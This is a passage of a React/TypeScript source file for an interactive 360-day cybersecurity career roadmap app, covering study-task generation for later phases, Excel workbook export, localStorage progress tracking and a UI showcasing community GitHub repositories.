          "Scan target Docker image configurations seeking legacy system CVES using Trivy CLI tools.",
          "Write secure RBAC rule configurations managing resource clearances inside Kubernetes spaces.",
          "Deploy automated SAST (Semgrep) and dependency checker scans inside GitHub workflows.",
          "Deploy automated DAST spiders across active containerized pipelines to expose web flaws."
        ];
        outcome = `Mastery in compiling secure Docker profiles, scanning orchestrations, and scripting DevSecOps engines.`;
      } else {
        domain = "Advanced Security";
        diff = "Advanced";
        topic = `Advanced Concepts: Day ${d - 285}/15 - Future paradigms`;
        tasks = [
          "Examine computational layouts of Homomorphic and Zero-Knowledge encryption math models.",
          "Familiarize with post-quantum lattice-based security guidelines chosen by NIST standards.",
          "Reverse engineer basic IoT firmware binaries looking for hardcoded administrator keys.",
          "Analyze API service boundaries using JWT authentications and strict rate limiting rules.",
          "Facilitate mock tabletop simulation exercises coordination for enterprise ransomware infections.",
          "Collect system proof files and log captures preparing for official compliance audits."
        ];
        outcome = `Overview of advanced security engineering frameworks, SCADA setups, API safety, and auditing proofs.`;
      }
    } else { // Phase 7 (Days 301–360)
      hours = 3;
      if (d <= 310) {
        domain = "Resume Prep";
        diff = "Beginner";
        topic = `Resume Refinement: Day ${d - 300}/10 - ATS keyword integrations`;
        tasks = [
          "Draft technical experience sections focusing on metric-oriented success models.",
          "Incorporate high-impact security keywords (NMAP, Splunk, GPO baseline configs, GPG keys).",
          "Structure standard resume file parsers in Resumake to bypass automated ATS filters safely."
        ];
        outcome = `Created a highly optimized,ATS-aligned single-page technical resume.`;
      } else if (d <= 315) {
        domain = "LinkedIn Elevate";
        diff = "Beginner";
        topic = `LinkedIn Optimization: Day ${d - 310}/5 - Network expansion`;
        tasks = [
          "Write a polished professional profile headline showcasing certification achievements.",
          "Create short post summaries capturing personal home lab configuration milestones in detail.",
          "Search and connect with local cybersecurity and technical recruitment profiles on LinkedIn."
        ];
        outcome = `Established an active online professional identity signaling technical capabilities.`;
      } else if (d <= 320) {
        domain = "GitHub Portfolio";
        diff = "Intermediate";
        topic = `GitHub Portfolio: Day ${d - 315}/5 - Markdown writeup layouts`;
        tasks = [
          "Construct a centralized public GitHub workspace showcase to host homelab artifacts.",
          "Compose detailed markdown readmes illustrating pfSense and Splunk network layouts.",
          "Post clean security automation script lines complete with clear syntax checklists."
        ];
        outcome = `Generated a tangible technical portfolio illustrating active hands-on configurations.`;
      } else if (d <= 325) {
        domain = "Bug Bounties";
        diff = "Intermediate";
        topic = `Bug Bounties: Day ${d - 320}/5 - Platform scoping rules`;
        tasks = [
          "Register on professional ethical hacking coordinates HackerOne and Bugcrowd.",
          "Examine target scoping manuals and legal exception specifications within open campaigns.",
          "Perform passive enumerations seeking minor subroute configurations errors."
        ];
        outcome = `Informed capability to dissect legal program boundaries and document system vulnerabilities.`;
      } else if (d <= 340) {
        domain = "Tech Interviews";
        diff = "Intermediate";
        topic = `Technical Interview Prep: Day ${d - 325}/15 - Security concept drills`;
        tasks = [
          "Draft descriptive answers covering TCP flags, IP handshakes, and network packet structures.",
          "Solve practice technical interview banks covering OWASP web vulnerabilities and logs.",
          "Perform 60-minute mock technical examinations focusing on Incident Analyst L1 profiles."
        ];
        outcome = `Competence in articulating technical answers and solving challenges under pressure.`;
      } else if (d <= 345) {
        domain = "Behavioral Interviews";
        diff = "Intermediate";
        topic = `Behavioral Interview Prep: Day ${d - 340}/5 - STAR scenario builds`;
        tasks = [
          "Format personalized STAR methodology templates capturing professional resolve.",
          "Detail scenarios resolving team friction during critical network outages.",
          "Perform behavioral evaluations assessing speaking poise, confidence, and metrics."
        ];
        outcome = `Familiarity with structuring high-impact professional narratives during HR screenings.`;
      } else {
        domain = "Job Campaigns";
        diff = "Advanced";
        topic = `Job Search Campaign: Day ${d - 345}/15 - 5 applications a day`;
        tasks = [
          "Track local and remote SOC Analyst roles across specialized job portals daily.",
          "Submit 5 customized, ATS-aligned resumes tailored to match target job post parameters.",
          "Coordinate follow-up introductory notes to corporate recruiters highlighting project outputs."
        ];
        outcome = `Placed into a professional entry-level cybersecurity position through direct, structured campaigns.`;
      }
    }

    data.push({
      day: d,
      week: Math.floor((d - 1) / 7) + 1,
      phaseId: pm.id,
      phaseName: pm.name,
      domain,
      topic,
      tasks,
      primaryRes: pm.pRes,
      secondaryRes: pm.sRes,
      hours,
      difficulty: diff,
      outcome
    });
  }
  return data;
};

export default function App() {
  const [roadmap] = useState<DayData[]>(() => generate360Days());
  const [selectedPhase, setSelectedPhase] = useState<string>("Phase 1");
  const [searchTerm, setSearchTerm] = useState<string>("");
  const [selectedDay, setSelectedDay] = useState<DayData | null>(null);
  
  // Tab routing: curriculum vs github-vault
  const [activeTab, setActiveTab] = useState<"curriculum" | "github-vault">("curriculum");
  const [selectedRepoId, setSelectedRepoId] = useState<string>("hacker-roadmap");
  const [copiedText, setCopiedText] = useState<string | null>(null);

  // Local storage tracker for companion repositories status
  const [repoStates, setRepoStates] = useState<Record<string, "In Progress" | "Completed" | "Starred" | "">>(() => {
    try {
      const saved = localStorage.getItem("cyber_roadmap_repos");
      return saved ? JSON.parse(saved) : {};
    } catch {
      return {};
    }
  });

  // Local storage trackers for progress persistences
  const [completedDays, setCompletedDays] = useState<Record<number, "✅" | "⏳" | "">>(() => {
    try {
      const saved = localStorage.getItem("cyber_roadmap_completed");
      return saved ? JSON.parse(saved) : {};
    } catch {
      return {};
    }
  });

  const [notes, setNotes] = useState<Record<number, string>>(() => {
    try {
      const saved = localStorage.getItem("cyber_roadmap_notes");
      return saved ? JSON.parse(saved) : {};
    } catch {
      return {};
    }
  });

  useEffect(() => {
    localStorage.setItem("cyber_roadmap_completed", JSON.stringify(completedDays));
  }, [completedDays]);

  useEffect(() => {
    localStorage.setItem("cyber_roadmap_notes", JSON.stringify(notes));
  }, [notes]);

  useEffect(() => {
    localStorage.setItem("cyber_roadmap_repos", JSON.stringify(repoStates));
  }, [repoStates]);

  const toggleRepoStatus = (repoId: string, status: "In Progress" | "Completed" | "Starred" | "") => {
    setRepoStates(prev => {
      const current = prev[repoId] || "";
      const next = current === status ? "" : status;
      return { ...prev, [repoId]: next };
    });
  };

  const handleCopyCommand = (cmd: string, id: string) => {
    navigator.clipboard.writeText(cmd);
    setCopiedText(id);
    setTimeout(() => setCopiedText(null), 2000);
  };

  const toggleStatus = (dayNum: number) => {
    setCompletedDays(prev => {
      const current = prev[dayNum] || "";
      let next: "✅" | "⏳" | "" = "";
      if (current === "") next = "⏳";
      else if (current === "⏳") next = "✅";
      return { ...prev, [dayNum]: next };
    });
  };

  const handleNotesChange = (dayNum: number, txt: string) => {
    setNotes(prev => ({ ...prev, [dayNum]: txt }));
  };

  // Computations
  const totalDays = 360;
  const completedCount = Object.values(completedDays).filter(s => s === "✅").length;
  const inProgressCount = Object.values(completedDays).filter(s => s === "⏳").length;
  const percentComplete = Math.round((completedCount / totalDays) * 100);

  // Filter roadmap items
  const filteredDays = roadmap.filter(item => {
    const isPhase = item.phaseId === selectedPhase;
    const matchesSearch = item.topic.toLowerCase().includes(searchTerm.toLowerCase()) || 
                          item.domain.toLowerCase().includes(searchTerm.toLowerCase()) || 
                          item.outcome.toLowerCase().includes(searchTerm.toLowerCase());
    return isPhase && matchesSearch;
  });

  const uniquePhases = [
    { id: "Phase 1", name: "IT & Networks Foundations (Days 1–30)" },
    { id: "Phase 2", name: "Security Fundamentals (Days 31–75)" },
    { id: "Phase 3", name: "Network & System Security (Days 76–120)" },
    { id: "Phase 4", name: "Ethical Hacking & Pentesting (Days 121–210)" },
    { id: "Phase 5", name: "IR & Threat Hunting (Days 211–255)" },
    { id: "Phase 6", name: "DevSecOps & Cloud Security (Days 256–300)" },
    { id: "Phase 7", name: "Career Launch & Portfolio (Days 301–360)" }
  ];

  // ExcelJS Client Generation matching spreadsheet styles perfectly!
  const handleExportExcel = async () => {
    const wb = new ExcelJS.Workbook();
    
    // Theme configurations
    const themeColor = "1F4E78"; // deep navy
    const zebraColor = "F2F6FA";
    
    // SHEET 1: DASHBOARD
    const ws_dash = wb.addWorksheet("DASHBOARD");
    ws_dash.views = [{ showGridLines: true }];
    
    ws_dash.getCell("B2").value = "360-DAY CYBERSECURITY CAREER ROADMAP";
    ws_dash.getCell("B2").font = { name: "Segoe UI", size: 16, bold: true, color: { argb: "1F4E78" } };
    ws_dash.getCell("B3").value = "A Complete Career-to-Combat Curriculum for Aspiring Cyber Professionals";
    ws_dash.getCell("B3").font = { name: "Segoe UI", size: 11, italic: true, color: { argb: "595959" } };
    
    ws_dash.getCell("B5").value = "Overall Progress Tracker:";
    ws_dash.getCell("B5").font = { name: "Segoe UI", size: 10, bold: true };
    ws_dash.getCell("C5").value = `${completedCount} of 360 Days Completed (${percentComplete}%)`;
    ws_dash.getCell("C5").font = { name: "Segoe UI", size: 10 };

    ws_dash.getCell("B7").value = "CURRICULUM PHASES OVERVIEW";
    ws_dash.getCell("B7").font = { name: "Segoe UI", size: 12, bold: true, color: { argb: "1F4E78" } };

    const dashHeaders = ["Phase ID", "Phase Name", "Timeline", "Core Technical Focus", "Target Credentials & Practical Caps"];
    dashHeaders.forEach((h, i) => {
      const cell = ws_dash.getCell(9, i + 2);
      cell.value = h;
      cell.font = { name: "Segoe UI", size: 11, bold: true, color: { argb: "FFFFFF" } };
      cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: themeColor } };
      cell.alignment = { horizontal: "center", vertical: "middle", wrapText: true };
    });

    const summaries = [
      ["Phase 1", "IT & Networking Foundations", "Days 1–30", "OSI Model, Core Protocols, Lin/Win CLI, Home Lab, Wireshark", "CompTIA Network+, Bandit Wargame"],
      ["Phase 2", "Security Fundamentals", "Days 31–75", "CIA Triad, Cryptography, Identity/IAM, OWASP Top 10, DVWA", "ISC2 Certified in Cybersecurity (CC)"],
      ["Phase 3", "Network & System Security", "Days 76–120", "pfSense, SIEM (Splunk Free), Log Audits, Nessus, Hardening, AD", "CompTIA Security+, Splunk Certified"],
      ["Phase 4", "Ethical Hacking & Penetration Testing", "Days 121–210", "OSINT, Active Scanning (Nmap), Exploits, PrivEsc, Pivoting", "eJPT, HTB Certified Pentester (CPTS)"],
      ["Phase 5", "Incident Response & Threat Hunting", "Days 211–255", "IR Lifecycles, RAM Forensics (Volatility), Autopsy, MITRE, YARA", "CompTIA CySA+, GCIH (Study Only)"],
      ["Phase 6", "DevSecOps & Cloud Security", "Days 256–300", "AWS/Azure Security, Docker, Kubernetes, CI/CD pipelines, APIs", "AWS Security Specialty, CCSP"],
      ["Phase 7", "Career Launch & Portfolio", "Days 301–360", "Metrics-based Resumes, GitHub Labs, Bug Bounty, Mock Interviews", "Professional Job Offer"]
    ];

    summaries.forEach((row, rIdx) => {
      row.forEach((val, cIdx) => {
        const cell = ws_dash.getCell(rIdx + 10, cIdx + 2);
        cell.value = val;
        cell.font = { name: "Segoe UI", size: 10 };
        cell.alignment = cIdx === 0 || cIdx === 2 ? { horizontal: "center" } : { horizontal: "left", wrapText: true };
        cell.border = {
          left: { style: "thin", color: { argb: "D9D9D9" } },
          right: { style: "thin", color: { argb: "D9D9D9" } },
          top: { style: "thin", color: { argb: "D9D9D9" } },
          bottom: { style: "thin", color: { argb: "D9D9D9" } }
        };
        if (rIdx % 2 === 1) {
          cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: zebraColor } };
        }
      });
    });

    ws_dash.getColumn("B").width = 12;
    ws_dash.getColumn("C").width = 28;
    ws_dash.getColumn("D").width = 15;
    ws_dash.getColumn("E").width = 35;
    ws_dash.getColumn("F").width = 45;

    // SHEET 2: ROADMAP (THE MAIN SHEET)
    const ws_road = wb.addWorksheet("ROADMAP");
    ws_road.views = [{ showGridLines: true }];

    const roadHeaders = [
      "Day", "Week #", "Phase ID", "Phase Name", "Domain", "Daily Study Topic",
      "Task 1", "Task 2", "Task 3", "Task 4", "Task 5", "Task 6",
      "Primary Free Resource", "Secondary Free Resource", "Est Hours", "Difficulty", "Key Study Outcome",
      "Status", "Notes"
    ];

    roadHeaders.forEach((h, i) => {
      const cell = ws_road.getCell(4, i + 1);
      cell.value = h;
      cell.font = { name: "Segoe UI", size: 10, bold: true, color: { argb: "FFFFFF" } };
      cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: themeColor } };
      cell.alignment = { horizontal: "center", vertical: "middle", wrapText: true };
    });

    roadmap.forEach((item, rIdx) => {
      const rowNum = rIdx + 5;
      ws_road.getCell(rowNum, 1).value = item.day;
      ws_road.getCell(rowNum, 2).value = item.week;
      ws_road.getCell(rowNum, 3).value = item.phaseId;
      ws_road.getCell(rowNum, 4).value = item.phaseName;
      ws_road.getCell(rowNum, 5).value = item.domain;
      ws_road.getCell(rowNum, 6).value = item.topic;
      ws_road.getCell(rowNum, 7).value = item.tasks[0] || "";
      ws_road.getCell(rowNum, 8).value = item.tasks[1] || "";
      ws_road.getCell(rowNum, 9).value = item.tasks[2] || "";
      ws_road.getCell(rowNum, 10).value = item.tasks[3] || "";
      ws_road.getCell(rowNum, 11).value = item.tasks[4] || "";
      ws_road.getCell(rowNum, 12).value = item.tasks[5] || "";
      ws_road.getCell(rowNum, 13).value = item.primaryRes;
      ws_road.getCell(rowNum, 14).value = item.secondaryRes;
      ws_road.getCell(rowNum, 15).value = item.hours;
      ws_road.getCell(rowNum, 16).value = item.difficulty;
      ws_road.getCell(rowNum, 17).value = item.outcome;
      
      // Load current status from localStorage state
      const currentStatus = completedDays[item.day] || "";
      const currentNotes = notes[item.day] || "";
      ws_road.getCell(rowNum, 18).value = currentStatus;
      ws_road.getCell(rowNum, 19).value = currentNotes;

      // Formatting
      for (let c = 1; c <= 19; c++) {
        const cell = ws_road.getCell(rowNum, c);
        cell.font = { name: "Segoe UI", size: 10 };
        cell.border = {
          left: { style: "thin", color: { argb: "D9D9D9" } },
          right: { style: "thin", color: { argb: "D9D9D9" } },
          top: { style: "thin", color: { argb: "D9D9D9" } },
          bottom: { style: "thin", color: { argb: "D9D9D9" } }
        };
        // Zebra striping
        if (rowNum % 2 === 1) {
          cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: zebraColor } };
        }
        
        // Alignments
        if (c <= 3 || c === 15 || c === 16 || c === 18) {
          cell.alignment = { horizontal: "center", vertical: "middle" };
        } else {
          cell.alignment = { horizontal: "left", vertical: "middle", wrapText: true };
        }
        
        // Status fills coloring
        if (c === 18) {
          if (currentStatus === "✅") {
            cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: "E2EFDA" } }; // green
          } else if (currentStatus === "⏳") {
            cell.fill = { type: "pattern", pattern: "solid", fgColor: { argb: "FFF2CC" } }; // yellow
          }
        }
      }
    });

    // Set column widths
    const colWidths = [6, 8, 10, 22, 18, 35, 25, 25, 25, 25, 25, 25, 25, 25, 9, 12, 38, 9, 15];
    colWidths.forEach((w, idx) => {
      ws_road.getColumn(idx + 1).width = w;
    });

    // Write buffer and trigger file saver download
    const buffer = await wb.xlsx.writeBuffer();
    const blob = new Blob([buffer], { type: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet" });
    const url = window.URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = "Cybersecurity_Roadmap_360.xlsx";
    a.click();
    window.URL.revokeObjectURL(url);
  };

  const handleDownloadPython = () => {
    // Generate a simple anchor element to trigger the download of '/generate_roadmap.py'
    const a = document.createElement("a");
    a.href = "/generate_roadmap.py";
    a.download = "generate_roadmap.py";
    a.click();
  };

  return (
    <div id="learning-roadmap-app" className="min-h-screen bg-slate-50 text-slate-950 font-sans">
      {/* Upper Navigation Strip */}
      <header className="bg-slate-900 text-white shadow-md">
        <div className="max-w-7xl mx-auto px-4 md:px-8 py-4 flex flex-col md:flex-row md:items-center md:justify-between gap-4">
          <div className="flex items-center gap-3">
            <div className="bg-blue-600 p-2.5 rounded-lg shadow-inner">
              <Shield className="w-6 h-6 text-white" />
            </div>
            <div>
              <h1 className="text-xl md:text-2xl font-bold tracking-tight">360-Day Cybersecurity Roadmap</h1>
              <p className="text-xs text-slate-400">Professional Interactive Career Guide & Workbook Generator</p>
            </div>
          </div>
          
          <div className="flex flex-wrap gap-2.5">
            <button 
              id="btn-dl-excel"
              onClick={handleExportExcel}
              className="px-4 py-2.5 bg-emerald-600 hover:bg-emerald-700 text-white rounded-lg text-sm font-semibold flex items-center gap-2 cursor-pointer transition shadow-sm"
            >
              <FileSpreadsheet className="w-4 h-4" />
              Download Excel Workbook
            </button>
            <button 
              id="btn-dl-py"
              onClick={handleDownloadPython}
              className="px-4 py-2.5 bg-blue-600 hover:bg-blue-700 text-white rounded-lg text-sm font-semibold flex items-center gap-2 cursor-pointer transition shadow-sm"
            >
              <Terminal className="w-4 h-4" />
              Get Python Generator
            </button>
          </div>
        </div>
      </header>

      <main className="max-w-7xl mx-auto px-4 md:px-8 py-8">
        {/* Statistics KPIs dashboard widgets */}
        <section className="grid grid-cols-2 lg:grid-cols-4 gap-6 mb-8">
          <div id="stat-completed" className="bg-white rounded-xl py-5 px-6 shadow-sm border border-slate-200">
            <div className="flex items-center justify-between">
              <div className="text-sm font-medium text-slate-500">Days Completed</div>
              <CheckCircle className="w-5 h-5 text-emerald-600" />
            </div>
            <div className="text-2xl md:text-3xl font-bold mt-2 text-slate-900">{completedCount} <span className="text-sm text-slate-400 font-normal">/ 360</span></div>
            <div className="text-xs text-slate-400 mt-1">Check off days to trace progress</div>
          </div>

          <div id="stat-progressing" className="bg-white rounded-xl py-5 px-6 shadow-sm border border-slate-200">
            <div className="flex items-center justify-between">
              <div className="text-sm font-medium text-slate-500">In Progress</div>
              <Clock className="w-5 h-5 text-amber-500" />
            </div>
            <div className="text-2xl md:text-3xl font-bold mt-2 text-slate-900">{inProgressCount}</div>
            <div className="text-xs text-slate-400 mt-1">Active items currently learning</div>
          </div>

          <div id="stat-remaining" className="bg-white rounded-xl py-5 px-6 shadow-sm border border-slate-200">
            <div className="flex items-center justify-between">
              <div className="text-sm font-medium text-slate-500">Remaining Days</div>
              <AlertCircle className="w-5 h-5 text-blue-500" />
            </div>
            <div className="text-2xl md:text-3xl font-bold mt-2 text-slate-900">{360 - completedCount}</div>
            <div className="text-xs text-slate-400 mt-1">Focus zones left to conquer</div>
          </div>

          <div id="stat-percent" className="bg-white rounded-xl py-5 px-6 shadow-sm border border-slate-200">
            <div className="flex items-center justify-between mb-1">
              <div className="text-sm font-medium text-slate-500">Completion Percent</div>
              <Award className="w-5 h-5 text-blue-600" />
            </div>
            <div className="text-2xl md:text-3xl font-bold text-slate-900">{percentComplete}%</div>
            <div className="w-full bg-slate-100 rounded-full h-2 mt-2">
              <div 
                className="bg-blue-600 h-2 rounded-full transition-all duration-300" 
                style={{ width: `${percentComplete}%` }}
              ></div>
            </div>
          </div>
        </section>

        {/* Toggle Hub Selection View */}
        <div className="flex justify-center gap-4 mb-8 bg-slate-900/5 p-1.5 rounded-2xl max-w-md mx-auto border border-slate-200">
          <button 
            id="view-curriculum-tab"
            onClick={() => setActiveTab("curriculum")}
            className={`flex-1 py-3 px-4 rounded-xl font-bold text-sm tracking-tight transition flex items-center justify-center gap-2 cursor-pointer ${
              activeTab === "curriculum"
                ? "bg-slate-900 text-white shadow-md"
                : "text-slate-600 hover:text-slate-900"
            }`}
          >
            <BookOpen className="w-4 h-4" />
            360-Day Curriculum
          </button>
          <button 
            id="view-github-suite-tab"
            onClick={() => setActiveTab("github-vault")}
            className={`flex-1 py-3 px-4 rounded-xl font-bold text-sm tracking-tight transition flex items-center justify-center gap-2 cursor-pointer ${
              activeTab === "github-vault"
                ? "bg-slate-900 text-white shadow-md"
                : "text-slate-600 hover:text-slate-900"
            }`}
          >
            <Github className="w-4 h-4" />
            Mastery GitHub Repos
          </button>
        </div>

        {activeTab === "curriculum" ? (
          /* Phase Layout Tabs selectors */
          <section className="bg-white rounded-xl shadow-sm border border-slate-200 overflow-hidden mb-8">
            <div className="border-b border-slate-200 bg-slate-50 p-4">
              <h2 className="text-base font-bold tracking-tight text-slate-900 flex items-center gap-2">
                <BookOpen className="w-5 h-5 text-slate-500" />
                CYBERSECURTY CORE CURRICULUM TIMELINE
              </h2>
            </div>
            <div className="flex flex-wrap border-b border-slate-100 bg-white">
              {uniquePhases.map(p => (
                <button
                  key={p.id}
                  onClick={() => setSelectedPhase(p.id)}
                  className={`flex-1 min-w-[200px] text-center px-4 py-3 text-xs md:text-sm font-semibold border-b-2 hover:bg-slate-50 cursor-pointer transition ${
                    selectedPhase === p.id 
                      ? "border-blue-600 text-blue-600 bg-blue-50/20" 
                      : "border-transparent text-slate-600 hover:text-slate-900"
                  }`}
                >
                  {p.name}
                </button>
              ))}
            </div>

            {/* Filtering Search row */}
            <div className="p-4 border-b border-slate-100 bg-white flex flex-col md:flex-row gap-4 justify-between items-center">
              <div className="relative w-full md:max-w-md">
                <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none">
                  <Search className="h-4 w-4 text-slate-400" />
                </div>
                <input
                  type="text"
                  placeholder="Search daily topics, domains, or study key terms..."
                  value={searchTerm}
                  onChange={e => setSearchTerm(e.target.value)}
                  className="block w-full pl-10 pr-3 py-2 border border-slate-200 rounded-lg text-sm bg-slate-50 placeholder-slate-400 focus:outline-none focus:ring-1 focus:ring-blue-500 focus:border-blue-500"
                />
              </div>
              
              <div className="text-xs text-slate-400 font-medium">
                Showing {filteredDays.length} of {roadmap.filter(d => d.phaseId === selectedPhase).length} Days in Current Phase
              </div>
            </div>

            {/* Days Grid Scroll view */}
            <div id="calendar-days-grid" className="p-6 bg-slate-50/50 grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-6">
              {filteredDays.map(item => {
                const status = completedDays[item.day] || "";
                return (
                  <div 
                    key={item.day}
                    className={`bg-white rounded-xl border p-5 shadow-sm transition hover:shadow-md cursor-pointer flex flex-col justify-between ${
                      status === "✅" ? "border-emerald-200 bg-emerald-50/5" : (status === "⏳" ? "border-amber-200 bg-amber-50/5" : "border-slate-200")
                    }`}
                    onClick={() => setSelectedDay(item)}
                  >
                    <div>
                      <div className="flex items-center justify-between mb-3.5">
                        <div className="flex items-center gap-2">
                          <span className="font-bold text-slate-900 bg-slate-100 px-2.5 py-0.5 rounded text-xs">
                            Day {item.day}
                          </span>
                          <span className="text-xs text-slate-400">
                            Week {item.week}
                          </span>
                        </div>
                        
                        {/* Active click status indicators */}
                        <button 
                          onClick={(e) => {
                            e.stopPropagation();
                            toggleStatus(item.day);
                          }}
                          className={`w-8 h-8 rounded-full border flex items-center justify-center transition hover:scale-105 cursor-pointer ${
                            status === "✅" 
                              ? "bg-emerald-100 border-emerald-300 text-emerald-700" 
                              : (status === "⏳" 
                                ? "bg-amber-100 border-amber-300 text-amber-700" 
                                : "bg-slate-50 hover:bg-slate-100 border-slate-200 text-slate-400")
                          }`}
                          title="Toggle: Not Started -> In Progress -> Completed"
                        >
                          {status === "✅" ? "✓" : (status === "⏳" ? "⏳" : "+")}
                        </button>
                      </div>

                      <div className="text-xs font-bold text-blue-600 uppercase tracking-wider mb-1">{item.domain}</div>
                      <h3 className="text-base font-bold text-slate-900 leading-snug line-clamp-2">{item.topic}</h3>
                      <p className="text-xs text-slate-500 mt-2 line-clamp-2">{item.outcome}</p>
                    </div>

                    <div className="mt-5 pt-3.5 border-t border-slate-100 flex items-center justify-between text-xs text-slate-400 font-medium">
                      <span className="flex items-center gap-1">
                        Difficulty: 
                        <strong className={`font-semibold ${
                          item.difficulty === "Advanced" ? "text-rose-500" : (item.difficulty === "Intermediate" ? "text-amber-500" : "text-emerald-500")
                        }`}>{item.difficulty}</strong>
                      </span>
                      <span>Est Time: {item.hours} hrs</span>
                    </div>
                  </div>
                );
              })}
            </div>
          </section>
        ) : (
          /* REPOSITORY VAULT VIEW */
          <div id="github-mastery-vault" className="space-y-8 animate-fade-in mb-10">
            {/* Header / Intro section */}
            <div className="bg-slate-900 text-white p-6 md:p-8 rounded-2xl shadow-md border border-slate-800 flex flex-col md:flex-row justify-between items-center gap-6">
              <div className="space-y-2">
                <div className="inline-flex items-center gap-2 bg-blue-500/20 text-blue-400 px-3 py-1 rounded-full text-xs font-bold font-mono">
                  <Sparkles className="w-3.5 h-3.5" />
                  COMMUNITY ROADMAP OUTPOST
                </div>
                <h2 className="text-xl md:text-3xl font-extrabold tracking-tight">Cybersecurity Mastery Suite</h2>
                <p className="text-slate-300 text-xs md:text-sm max-w-2xl leading-relaxed">
                  These 5 popular community-authored repositories provide academic-grade command matrices, curriculum paths, and reference guides that sync directly alongside your 360-day study tracker. All credit is dedicated to their original open-source creators!
                </p>
              </div>
              <div className="bg-white/5 backdrop-blur-sm p-4 rounded-xl border border-white/10 text-center w-full md:w-auto shrink-0 min-w-[150px]">
                <div className="text-2xl font-black text-amber-400 font-mono">5 / 5</div>
                <div className="text-[10px] text-slate-400 uppercase tracking-wider font-semibold mt-0.5">Master Repos</div>
              </div>
            </div>

            {/* Repos Cards Matrix */}
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-5 gap-4">
              {masteryRepos.map(repo => {
                const state = repoStates[repo.id] || "";
                const isSelected = selectedRepoId === repo.id;
                
                // Get appropriate descriptive icon
                let IconComponent = Terminal;
                if (repo.id === "Ultimate-Hacker-Roadmap") IconComponent = Cpu;
                if (repo.id === "Ethical-Hacking-Roadmap") IconComponent = Shield;
                if (repo.id === "awesome-ethical-hacking-resources") IconComponent = Bookmark;
                if (repo.id === "Cybersecurity-Mastery-Roadmap") IconComponent = Layers;

                return (
                  <div 
                    key={repo.id}
                    onClick={() => setSelectedRepoId(repo.id)}
                    className={`bg-white rounded-xl border p-5 shadow-sm transition hover:shadow-md cursor-pointer flex flex-col justify-between select-none ${
                      isSelected 
                        ? "border-blue-600 ring-2 ring-blue-600/15 bg-blue-50/5" 
                        : "border-slate-200"
                    }`}
                  >
                    <div>
                      <div className="flex items-center justify-between mb-4">
                        <div className={`p-2 rounded-lg ${isSelected ? "bg-blue-600 text-white" : "bg-slate-100 text-slate-600"}`}>
                          <IconComponent className="w-5 h-5" />
                        </div>
                        {/* Interactive local status buttons on card directly */}
                        <div className="flex items-center gap-1.5" onClick={e => e.stopPropagation()}>
                          <button
                            onClick={() => toggleRepoStatus(repo.id, "Starred")}
                            className={`p-1 rounded hover:bg-slate-100 transition truncate text-xs ${state === "Starred" ? "text-amber-500 scale-110" : "text-slate-300 hover:text-slate-500"}`}
                            title="Star Repository"
                          >
                            ★
                          </button>
                          <button
                            onClick={() => toggleRepoStatus(repo.id, "In Progress")}
                            className={`p-1 rounded hover:bg-slate-100 transition truncate text-xs ${state === "In Progress" ? "text-blue-500 scale-110 font-bold" : "text-slate-300 hover:text-slate-500"}`}
                            title="Mark Active Study"
                          >
                            ⏳
                          </button>
                          <button
                            onClick={() => toggleRepoStatus(repo.id, "Completed")}
                            className={`p-1 rounded hover:bg-slate-100 transition truncate text-xs ${state === "Completed" ? "text-emerald-500 scale-110 font-bold" : "text-slate-300 hover:text-slate-500"}`}
                            title="Mark Fully Read"
                          >
                            ✓
                          </button>
                        </div>
                      </div>

                      <h3 className="font-extrabold text-slate-900 leading-tight text-sm tracking-tight">{repo.name}</h3>
                      <p className="text-[10px] text-slate-400 font-mono mt-0.5">@{repo.repoPath}</p>
                      {repo.creator && (
                        <p className="text-[10px] text-slate-500 mt-1">
                          Created by: <a href={repo.creatorUrl} target="_blank" rel="noopener noreferrer" className="font-semibold text-slate-600 hover:text-blue-600 hover:underline">{repo.creator.split(" (")[0]}</a>
                        </p>
                      )}
                      <p className="text-xs text-slate-500 mt-2.5 line-clamp-3 leading-normal">{repo.focus}</p>
                    </div>

                    <div className="mt-4 pt-3.5 border-t border-slate-100 flex items-center justify-between">
                      <span className="text-[10px] font-bold uppercase tracking-wide text-blue-600">
                        {repo.linkedPhases.length === 7 ? "All Phases" : repo.linkedPhases.join(" & ")}
                      </span>
                      {state && (
                        <span className={`text-[9px] font-bold px-1.5 py-0.5 rounded ${
                          state === "Completed" ? "bg-emerald-100 text-emerald-800" : (state === "In Progress" ? "bg-blue-100 text-blue-800" : "bg-amber-100 text-amber-800")
                        }`}>
                          {state}
                        </span>
                      )}
                    </div>
                  </div>
                );
              })}
            </div>

            {/* Selected Work Bench Container */}
            {(() => {
              const activeRepo = masteryRepos.find(r => r.id === selectedRepoId) || masteryRepos[0];
              return (
                <div className="grid grid-cols-1 lg:grid-cols-3 gap-8 bg-white border border-slate-200 rounded-2xl p-6 md:p-8 shadow-sm">
                  {/* Repo summary & checklists column */}
                  <div className="lg:col-span-1 space-y-6">
                    <div>
                      <div className="flex items-center gap-2 mb-2 text-slate-400">
                        <Github className="w-5 h-5" />
                        <span className="text-xs font-mono font-bold">GITHUB REPO PROFILE</span>
                      </div>
                      <h3 className="text-2xl font-extrabold text-slate-900 tracking-tight leading-tight">{activeRepo.name}</h3>
                      <div className="flex flex-col gap-1 mt-1">
                        <a 
                          href={activeRepo.url}
                          target="_blank"
                          rel="noopener noreferrer"
                          className="inline-flex items-center gap-1.5 text-xs text-blue-600 hover:text-blue-800 hover:underline font-semibold"
                        >
                          @{activeRepo.repoPath}
                          <ExternalLink className="w-3.5 h-3.5" />
                        </a>
                        {activeRepo.creator && (
                          <div className="text-[11px] text-slate-500">
                            Original Creator:{" "}
                            <a 
                              href={activeRepo.creatorUrl}
                              target="_blank"
                              rel="noopener noreferrer"
                              className="font-bold text-slate-700 hover:text-blue-600 hover:underline"
                            >
                              {activeRepo.creator}
                            </a>
                          </div>
                        )}
                      </div>
                      <p className="text-sm text-slate-600 mt-4 leading-relaxed">{activeRepo.description}</p>
                    </div>

                    <div className="p-4 bg-blue-50/50 rounded-xl border border-blue-100/50">
                      <h4 className="text-xs font-bold text-blue-700 uppercase tracking-wider mb-1 flex items-center gap-1.5">
